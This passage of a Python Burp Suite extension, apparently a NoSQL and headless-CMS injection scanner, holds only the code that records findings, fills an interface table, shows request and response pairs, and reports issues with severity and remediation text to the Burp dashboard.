            severity=severity,
            confidence=confidence,
            engine=engine,
            title=title,
            url=url,
            param=param,
            encoding=encoding,
            trueRR=trueRR,
            falseRR=falseRR,
            detail=detail,
            remediation=remediation
        )

        with self._lock:
            self._findings.add(entry)
            row = self._findings.size() - 1

        def _refresh():
            self._table_model.fireTableRowsInserted(row, row)
        SwingUtilities.invokeLater(_refresh)

        self._log("[!] %s | %s | URL: %s | Param: %s" % (verdict, title, str(url), param))
        return CustomScanIssue(trueRR.getHttpService(), url, [baseRR, trueRR] if not falseRR else [baseRR, trueRR, falseRR],
                               title, detail, remediation, severity, confidence)


# ==============================================================================
# DATA MODELS FOR UI TABLE & BURP DASHBOARD ISSUES
# ==============================================================================
class FindingEntry(object):
    def __init__(self, idx, timestamp, verdict, severity, confidence, engine, title, url, param, encoding, trueRR, falseRR, detail, remediation):
        self.idx = idx
        self.timestamp = timestamp
        self.verdict = verdict
        self.severity = severity
        self.confidence = confidence
        self.engine = engine
        self.title = title
        self.url = url
        self.param = param
        self.encoding = encoding
        self.trueRR = trueRR
        self.falseRR = falseRR
        self.detail = detail
        self.remediation = remediation


class FindingsTableModel(AbstractTableModel):
    COLUMNS = ["#", "Time", "Verdict", "Severity", "Confidence", "Engine / CMS", "Vulnerability", "URL", "Parameter", "Encoding"]

    def __init__(self, findings):
        self._findings = findings

    def getRowCount(self):
        return self._findings.size()

    def getColumnCount(self):
        return len(self.COLUMNS)

    def getColumnName(self, col):
        return self.COLUMNS[col]

    def getValueAt(self, row, col):
        f = self._findings.get(row)
        return [
            str(f.idx), f.timestamp, f.verdict, f.severity, f.confidence,
            f.engine, f.title, str(f.url), f.param, f.encoding
        ][col]


class FindingsTable(JTable):
    def __init__(self, model, extender):
        JTable.__init__(self, model)
        self._extender = extender

    def changeSelection(self, row, col, toggle, extend):
        JTable.changeSelection(self, row, col, toggle, extend)
        model_row = self.convertRowIndexToModel(row)
        entry = self._extender._findings.get(model_row)
        self._extender._currently_displayed = entry.trueRR
        if entry.trueRR:
            self._extender._req_viewer.setMessage(entry.trueRR.getRequest(), True)
            self._extender._resp_viewer.setMessage(entry.trueRR.getResponse() or [], False)
        if entry.falseRR:
            self._extender._false_req_viewer.setMessage(entry.falseRR.getRequest(), True)
            self._extender._false_resp_viewer.setMessage(entry.falseRR.getResponse() or [], False)


class CustomScanIssue(IScanIssue):
    def __init__(self, httpService, url, httpMessages, name, detail, remediation, severity, confidence):
        self._httpService = httpService
        self._url = url
        self._httpMessages = httpMessages
        self._name = name
        self._detail = detail
        self._remediation = remediation
        self._severity = severity
        self._confidence = confidence

    def getUrl(self):
        return self._url

    def getIssueName(self):
        return "[ZR7] " + self._name

    def getIssueType(self):
        return 0x08000000

    def getSeverity(self):
        return self._severity

    def getConfidence(self):
        return self._confidence

    def getIssueBackground(self):
        return ("NoSQL Injection and Headless CMS Filter Injection occur when user-supplied parameters "
                "(in JSON bodies, URL query strings, or form data) are parsed into database operator objects "
                "such as $eq, $ne, $gt, $regex, $where, or CMS relational filters (Strapi, Directus, PayloadCMS, Drupal JSON:API).")

    def getRemediationBackground(self):
        return self._remediation

    def getIssueDetail(self):
        return self._detail

    def getRemediationDetail(self):
        return self._remediation

    def getHttpMessages(self):
        return self._httpMessages

    def getHttpService(self):
        return self._httpService
